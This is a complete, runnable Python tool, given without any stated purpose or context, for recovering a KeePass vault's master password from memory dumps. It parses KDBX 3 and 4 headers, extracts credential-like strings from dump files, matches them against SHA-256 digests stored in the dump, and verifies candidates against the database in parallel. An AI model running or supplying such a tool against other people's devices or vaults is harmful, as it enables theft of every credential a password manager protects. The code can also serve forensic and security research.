import argparse
import hashlib
import hmac
import multiprocessing as mp
import os
import re
import struct
import sys
from dataclasses import dataclass, field
from pathlib import Path

from Crypto.Cipher import AES

SIG1 = 0x9AA2D903
SIG2 = 0xB54BFB67

AES_KDF_UUID = bytes.fromhex("c9d9f39a628a4460bf740d08c18a4fea")
ARGON2D_UUID = bytes.fromhex("ef636ddf8c29444b91f7a9a403e30a0c")
ARGON2ID_UUID = bytes.fromhex("9e298b1956db4773b23dfc3ec6f0a1e6")

HMAC_BLOCK_MAGIC = b"\x01"

ASCII_RUN = re.compile(rb"[\x20-\x7e]{4,80}")
UTF16_RUN = re.compile(rb"(?:[\x20-\x7e]\x00){4,80}")
PATHISH = re.compile(rb"[/\\]")
DOTTED = re.compile(rb"^[A-Za-z0-9_$]+(\.[A-Za-z0-9_$]+)+$")

NOISE = {
    b"password",
    b"passwordRepeatTextInputLayout",
    b"keyFileSelectionView",
    b"keyFileCheckBox",
    b"hardwareKeySelectionView",
    b"hardwareKeyCheckBox",
    b"master",
    b"master_key",
    b"password_key",
    b"null",
    b"true",
    b"false",
    b"shared_prefs",
    b"no_backup",
}


@dataclass
class Header:
    version: int
    master_seed: bytes = b""
    transform_seed: bytes = b""
    transform_rounds: int = 0
    encryption_iv: bytes = b""
    stream_start_bytes: bytes = b""
    kdf_uuid: bytes = b""
    kdf_params: dict = field(default_factory=dict)
    header_bytes: bytes = b""
    header_hmac: bytes = b""
    first_bytes: bytes = b""

    @property
    def major(self):
        return self.version >> 16

    @property
    def is_argon2(self):
        return self.kdf_uuid in (ARGON2D_UUID, ARGON2ID_UUID)


def parse_variant_dict(blob):
    out = {}
    off = 2

    while off < len(blob):
        kind = blob[off]
        off += 1

        if kind == 0:
            break

        name_len = struct.unpack_from("<I", blob, off)[0]
        off += 4

        name = blob[off:off + name_len].decode("utf-8")
        off += name_len

        value_len = struct.unpack_from("<I", blob, off)[0]
        off += 4

        value = blob[off:off + value_len]
        off += value_len

        if kind == 0x04:
            out[name] = struct.unpack("<I", value)[0]
        elif kind == 0x05:
            out[name] = struct.unpack("<Q", value)[0]
        elif kind == 0x08:
            out[name] = bool(value[0])
        elif kind == 0x0C:
            out[name] = struct.unpack("<i", value)[0]
        elif kind == 0x0D:
            out[name] = struct.unpack("<q", value)[0]
        elif kind == 0x18:
            out[name] = value.decode("utf-8")
        else:
            out[name] = value

    return out


def parse_header(data):
    sig1, sig2, version = struct.unpack_from("<III", data, 0)

    if sig1 != SIG1 or sig2 != SIG2:
        raise ValueError("not a KDBX file")

    h = Header(version=version)
    off = 12
    wide = h.major >= 4

    while True:
        if wide:
            field_id, size = struct.unpack_from("<BI", data, off)
            off += 5
        else:
            field_id, size = struct.unpack_from("<BH", data, off)
            off += 3

        value = data[off:off + size]
        off += size

        if field_id == 0:
            break
        elif field_id == 4:
            h.master_seed = value
        elif field_id == 5:
            h.transform_seed = value
        elif field_id == 6:
            h.transform_rounds = struct.unpack("<Q", value)[0]
        elif field_id == 7:
            h.encryption_iv = value
        elif field_id == 9:
            h.stream_start_bytes = value
        elif field_id == 11:
            h.kdf_params = parse_variant_dict(value)
            h.kdf_uuid = h.kdf_params.get("$UUID", b"")

    if h.major >= 4:
        h.header_bytes = data[:off]
        h.header_hmac = data[off + 32:off + 64]
        off += 64

    h.first_bytes = data[off:off + 40]

    return h


def aes_kdf(seed, rounds, composite):
    aes = AES.new(seed, AES.MODE_ECB)

    for _ in range(rounds):
        composite = aes.encrypt(composite)

    return hashlib.sha256(composite).digest()


def argon2_kdf(params, composite, identifier):
    from argon2.low_level import Type, hash_secret_raw

    return hash_secret_raw(
        secret=composite,
        salt=params["S"],
        time_cost=params["I"],
        memory_cost=params["M"] // 1024,
        parallelism=params["P"],
        hash_len=32,
        type=Type.ID if identifier else Type.D,
        version=params.get("V", 19),
    )


def composite_key(password):
    return hashlib.sha256(
        hashlib.sha256(password.encode("utf-8")).digest()
    ).digest()


def transformed_key(password, h):
    composite = composite_key(password)

    if h.is_argon2:
        return argon2_kdf(
            h.kdf_params,
            composite,
            h.kdf_uuid == ARGON2ID_UUID,
        )

    if h.major >= 4:
        return aes_kdf(
            h.kdf_params["S"],
            h.kdf_params["R"],
            composite,
        )

    return aes_kdf(
        h.transform_seed,
        h.transform_rounds,
        composite,
    )


def v3_master_key(transformed, h):
    return hashlib.sha256(h.master_seed + transformed).digest()


def v4_hmac_base(transformed, h):
    return hashlib.sha512(
        h.master_seed + transformed + HMAC_BLOCK_MAGIC
    ).digest()


def check_transformed(transformed, h):
    if h.major >= 4:
        key = hashlib.sha512(
            b"\xff" * 8 + v4_hmac_base(transformed, h)
        ).digest()

        return hmac.new(
            key,
            h.header_bytes,
            hashlib.sha256,
        ).digest() == h.header_hmac

    key = v3_master_key(transformed, h)

    first = AES.new(key, AES.MODE_ECB).decrypt(
        h.first_bytes[:16]
    )

    return (
        bytes(a ^ b for a, b in zip(first, h.encryption_iv))
        == h.stream_start_bytes[:16]
    )


def looks_like_credential(token):
    if not token or token in NOISE:
        return False

    if b" " in token or PATHISH.search(token) or DOTTED.match(token):
        return False

    return any(
        chr(b).isdigit() or not chr(b).isalpha()
        for b in token
    )


def candidates_from(dump):
    seen = {}

    for match in ASCII_RUN.finditer(dump):
        token = match.group()

        if looks_like_credential(token):
            seen.setdefault(token, match.start())

    for match in UTF16_RUN.finditer(dump):
        token = match.group().decode("utf-16-le").encode("utf-8")

        if looks_like_credential(token):
            seen.setdefault(token, match.start())

    return [token.decode("utf-8") for token in seen]


def scan_for_digests(dump, candidates):
    index = {}

    for candidate in candidates:
        raw = candidate.encode("utf-8")

        index[hashlib.sha256(raw).digest()] = candidate
        index[
            hashlib.sha256(hashlib.sha256(raw).digest()).digest()
        ] = candidate

    found = []
    seen = set()
    view = memoryview(dump)

    for offset in range(len(dump) - 31):
        hit = index.get(bytes(view[offset:offset + 32]))

        if hit is not None and hit not in seen:
            seen.add(hit)
            found.append(hit)

    return found


def _try_password(task):
    password, header = task

    try:
        return password, check_transformed(
            transformed_key(password, header),
            header,
        )
    except Exception:
        return password, False


def search_dump(dump, header, workers, cap):
    candidates = candidates_from(dump)

    if not candidates:
        return None, 0

    print(f"  {len(candidates)} candidates found")

    promoted = scan_for_digests(dump, candidates)

    if promoted:
        print(f"  {len(promoted)} candidates matched stored digests")
        ordered = promoted
    else:
        ordered = candidates[:cap]
        print(f"  testing {len(ordered)} candidates")

    ctx = mp.get_context(
        "fork" if sys.platform != "win32" else "spawn"
    )

    with ctx.Pool(workers) as pool:
        for password, valid in pool.imap_unordered(
            _try_password,
            [(candidate, header) for candidate in ordered],
            chunksize=1,
        ):
            if valid:
                return password, len(ordered)

    return None, len(ordered)


def get_dump_paths(path):
    dump_path = Path(path)

    if not dump_path.exists():
        raise SystemExit(f"dump path does not exist: {dump_path}")

    if dump_path.is_file():
        return [dump_path]

    if not dump_path.is_dir():
        raise SystemExit(f"not a file or directory: {dump_path}")

    files = sorted(p for p in dump_path.rglob("*") if p.is_file())

    if not files:
        raise SystemExit(f"no dump files found in: {dump_path}")

    return files


def main():
    ap = argparse.ArgumentParser()

    ap.add_argument("--dump", required=True)
    ap.add_argument("--kdbx", required=True)
    ap.add_argument(
        "--workers",
        type=int,
        default=min(10, os.cpu_count() or 4),
    )
    ap.add_argument("--max-candidates", type=int, default=200)

    args = ap.parse_args()

    dump_paths = get_dump_paths(args.dump)

    try:
        data = Path(args.kdbx).read_bytes()
        header = parse_header(data)
    except (OSError, ValueError, struct.error) as exc:
        print(f"error: {exc}")
        return 2

    print(f"KDBX {header.major}.{header.version & 0xFFFF}")

    if header.is_argon2:
        print("KDF: Argon2")
    elif header.major >= 4:
        print("KDF: AES-KDF")
    else:
        print("KDF: AES-KDF")

    total_tried = 0

    for dump_path in dump_paths:
        print(f"\nScanning: {dump_path}")

        try:
            dump = dump_path.read_bytes()
        except OSError as exc:
            print(f"  error: {exc}")
            continue

        print(f"  {len(dump)} bytes")

        password, tried = search_dump(
            dump,
            header,
            args.workers,
            args.max_candidates,
        )

        total_tried += tried

        if password is not None:
            print(f"\nVerified password: {password}")
            print(f"Candidates tested: {total_tried}")
            return 0

    print(f"\nNo password verified. Candidates tested: {total_tried}")
    return 1


if __name__ == "__main__":
    sys.exit(main())
